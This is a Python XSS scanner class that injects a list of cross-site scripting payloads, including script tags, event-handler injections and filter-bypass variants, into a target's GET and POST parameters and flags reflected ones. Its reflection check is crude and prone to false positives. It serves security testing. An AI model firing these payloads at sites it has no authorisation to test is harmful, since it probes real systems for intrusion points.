import requests
import urllib.parse
from typing import List, Dict
import re
import time

class XSSScanner:
    """Detect Cross-Site Scripting (XSS) vulnerabilities"""
    
    # XSS payloads
    XSS_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<keygen onfocus=alert('XSS') autofocus>",
        "<video><source onerror=alert('XSS')>",
        "<audio src=x onerror=alert('XSS')>",
        "<details open ontoggle=alert('XSS')>",
        "<marquee onstart=alert('XSS')>",
        "'-alert('XSS')-'",
        "\"><script>alert('XSS')</script>",
        "'><script>alert('XSS')</script>",
        "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
        "%3Cscript%3Ealert('XSS')%3C/script%3E",
    ]
    
    def __init__(self, target_url: str, timeout: int = 10):
        self.target_url = target_url
        self.timeout = timeout
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def test_parameter(self, param_name: str, method: str = 'GET', data: Dict = None) -> List[Dict]:
        """Test a parameter for XSS"""
        print(f"\n[*] Testing parameter: {param_name} ({method})")
        vulnerabilities = []
        
        for payload in self.XSS_PAYLOADS:
            try:
                if method == 'GET':
                    # Parse URL and modify parameter
                    parsed = urllib.parse.urlparse(self.target_url)
                    params = urllib.parse.parse_qs(parsed.query)
                    params[param_name] = [payload]
                    
                    test_query = urllib.parse.urlencode(params, doseq=True)
                    test_url = urllib.parse.urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, test_query, parsed.fragment
                    ))
                    
                    response = self.session.get(test_url, timeout=self.timeout)
                    
                else:  # POST
                    test_data = data.copy() if data else {}
                    test_data[param_name] = payload
                    response = self.session.post(self.target_url, data=test_data, timeout=self.timeout)
                
                # Check if payload is reflected in response
                if self._check_reflection(payload, response.text):
                    vuln = {
                        'type': 'Cross-Site Scripting (XSS)',
                        'severity': 'HIGH',
                        'parameter': param_name,
                        'method': method,
                        'payload': payload,
                        'evidence': f'Payload reflected in response'
                    }
                    vulnerabilities.append(vuln)
                    print(f"[!] XSS VULNERABLE: {param_name} with payload: {payload[:50]}")
                    
                    # Test if it's actually executable (check for script tags in raw HTML)
                    if self._is_executable(payload, response.text):
                        print(f"[!] CRITICAL: Payload appears to be executable!")
                        vuln['severity'] = 'CRITICAL'
                    
                    break  # Found vulnerability, move to next parameter
                
                time.sleep(0.3)
                
            except requests.exceptions.RequestException as e:
                print(f"[!] Request error: {e}")
                continue
        
        return vulnerabilities
    
    def _check_reflection(self, payload: str, response: str) -> bool:
        """Check if payload is reflected in the response"""
        # Remove URL encoding to match reflected content
        decoded_payload = urllib.parse.unquote(payload)
        
        # Check for exact match
        if payload in response or decoded_payload in response:
            return True
        
        # Check for partial matches (payload might be split or encoded)
        patterns = [
            'alert',
            'script',
            'onerror',
            'onload',
            'javascript:',
            'src=x',
            'onfocus'
        ]
        
        payload_lower = payload.lower()
        response_lower = response.lower()
        
        matches = sum(1 for pattern in patterns if pattern in payload_lower and pattern in response_lower)
        
        return matches >= 2  # If 2+ patterns match, likely reflected
    
    def _is_executable(self, payload: str, response: str) -> bool:
        """Check if payload appears to be executable (not encoded/escaped)"""
        dangerous_patterns = [
            r'<script[^>]*>',
            r'onerror\s*=',
            r'onload\s*=',
            r'onfocus\s*=',
            r'javascript:',
        ]
        
        for pattern in dangerous_patterns:
            if re.search(pattern, response, re.IGNORECASE):
                if re.search(pattern, payload, re.IGNORECASE):
                    return True
        
        return False
    
    def scan(self, params: List[str] = None, post_data: Dict = None) -> Dict:
        """Run XSS scan"""
        print(f"\n{'='*60}")
        print("CROSS-SITE SCRIPTING (XSS) SCANNER")
        print(f"{'='*60}")
        print(f"Target: {self.target_url}")
        
        all_vulnerabilities = []
        
        # Test GET parameters
        if params:
            for param in params:
                vulns = self.test_parameter(param, method='GET')
                all_vulnerabilities.extend(vulns)
        else:
            # Auto-detect from URL
            parsed = urllib.parse.urlparse(self.target_url)
            url_params = urllib.parse.parse_qs(parsed.query)
            for param in url_params.keys():
                vulns = self.test_parameter(param, method='GET')
                all_vulnerabilities.extend(vulns)
        
        # Test POST parameters
        if post_data:
            for param in post_data.keys():
                vulns = self.test_parameter(param, method='POST', data=post_data)
                all_vulnerabilities.extend(vulns)
        
        # Summary
        print(f"\n{'='*60}")
        print(f"XSS vulnerabilities found: {len(all_vulnerabilities)}")
        print(f"{'='*60}\n")
        
        return {
            'target': self.target_url,
            'vulnerabilities': all_vulnerabilities,
            'total_found': len(all_vulnerabilities)
        }
